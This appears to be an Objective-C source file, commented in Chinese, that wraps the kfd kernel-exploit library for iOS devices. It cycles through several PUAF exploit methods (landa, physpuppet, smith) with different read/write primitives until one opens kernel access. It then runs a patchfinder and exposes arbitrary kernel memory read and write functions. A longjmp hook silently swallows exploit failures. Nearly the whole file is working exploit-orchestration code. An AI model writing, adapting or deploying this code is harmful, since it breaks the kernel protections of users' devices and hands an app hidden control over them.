// obs_kernel.m —— 内核读写封装（调用 kfund 的 krw 层，不直接包含 libkfd.h）
//
// 注意：libkfd 是「纯头文件实现」，只能被一个编译单元包含，否则会重复定义。
// krw.m 已经包含了它，本文件只使用 krw.h 暴露的接口。

#import <Foundation/Foundation.h>
#include <setjmp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <sys/resource.h>

#include "fun/krw.h"
#include "kpf/patchfinder.h"

// libkfd 失败路径里的 exit(1) 被 -Dexit=obs_kfd_exit_hook 重定向到下面这个函数
static jmp_buf g_jb;
static volatile int g_jb_active = 0;

void obs_kfd_exit_hook(int code)
{
    (void)code;
    if (g_jb_active) {
        longjmp(g_jb, 1);
    }
    // 没有可回退的上下文时静默返回，避免直接杀掉 App
}

static uint64_t g_kfd = 0;
static char g_status[256] = "未初始化";

// enum puaf_method / kread_method / kwrite_method 的数值（来自 libkfd.h）
enum {
    OBS_PUAF_PHYSPUPPET = 0,
    OBS_PUAF_SMITH      = 1,
    OBS_PUAF_LANDA      = 2
};
enum {
    OBS_KREAD_KQUEUE = 0,
    OBS_KREAD_SEM    = 1
};
enum {
    OBS_KWRITE_DUP   = 0,
    OBS_KWRITE_SEM   = 1
};

const char *obs_kernel_init(void)
{
    if (g_kfd) {
        snprintf(g_status, sizeof(g_status), "已就绪 kfd=0x%llx", (unsigned long long)g_kfd);
        return g_status;
    }

    // kfd 要求较高的 fd 上限，否则 PUAF 阶段会失败/卡住
    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
        rl.rlim_cur = rl.rlim_max;
        setrlimit(RLIMIT_NOFILE, &rl);
    }

    // 按成功率排序，逐个尝试（kfund 默认是 landa + sem_open + sem_open）
    struct { int puaf; int kread; int kwrite; unsigned pages; const char *name; } tries[] = {
        { OBS_PUAF_LANDA,      OBS_KREAD_SEM, OBS_KWRITE_SEM, 2048, "landa+sem" },
        { OBS_PUAF_PHYSPUPPET, OBS_KREAD_SEM, OBS_KWRITE_SEM, 2048, "physpuppet+sem" },
        { OBS_PUAF_PHYSPUPPET, OBS_KREAD_KQUEUE, OBS_KWRITE_DUP, 1024, "physpuppet+kqueue" },
        { OBS_PUAF_SMITH,      OBS_KREAD_SEM, OBS_KWRITE_SEM, 1024, "smith+sem" },
    };
    int tryCount = (int)(sizeof(tries) / sizeof(tries[0]));
    const char *used = "none";

    for (int i = 0; i < tryCount && !g_kfd; i++) {
        if (setjmp(g_jb) == 0) {
            g_jb_active = 1;
            g_kfd = do_kopen(tries[i].pages, tries[i].puaf, tries[i].kread, tries[i].kwrite);
            g_jb_active = 0;
        } else {
            g_jb_active = 0;
            g_kfd = 0;
        }
        if (g_kfd) used = tries[i].name;
    }

    if (!g_kfd) {
        snprintf(g_status, sizeof(g_status), "kopen 返回 0");
        return g_status;
    }

    uint64_t kbase = get_vm_kernel_link_addr();

    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        run_kfd_patchfinder(g_kfd, kbase);
        g_jb_active = 0;
    } else {
        g_jb_active = 0;
        snprintf(g_status, sizeof(g_status), "kopen OK(0x%llx) 但 patchfinder 失败",
                 (unsigned long long)g_kfd);
        return g_status;
    }

    snprintf(g_status, sizeof(g_status), "内核读写就绪 [%s] · kfd=0x%llx · kbase=0x%llx · slide=0x%llx",
             used,
             (unsigned long long)g_kfd,
             (unsigned long long)kbase,
             (unsigned long long)get_kslide());
    return g_status;
}

int obs_kernel_read(uint64_t kaddr, void *dst, uint64_t size)
{
    if (!g_kfd || !dst || size == 0) return -1;
    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        do_kread(kaddr, dst, size);
        g_jb_active = 0;
        return 0;
    }
    g_jb_active = 0;
    return -2;
}

int obs_kernel_write(uint64_t kaddr, const void *src, uint64_t size)
{
    if (!g_kfd || !src || size == 0) return -1;
    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        do_kwrite((void *)src, kaddr, size);
        g_jb_active = 0;
        return 0;
    }
    g_jb_active = 0;
    return -2;
}

int obs_kernel_ready(void) { return g_kfd ? 1 : 0; }
uint64_t obs_kernel_base(void) { return get_vm_kernel_link_addr(); }
uint64_t obs_kernel_slide(void) { return g_kfd ? get_kslide() : 0; }
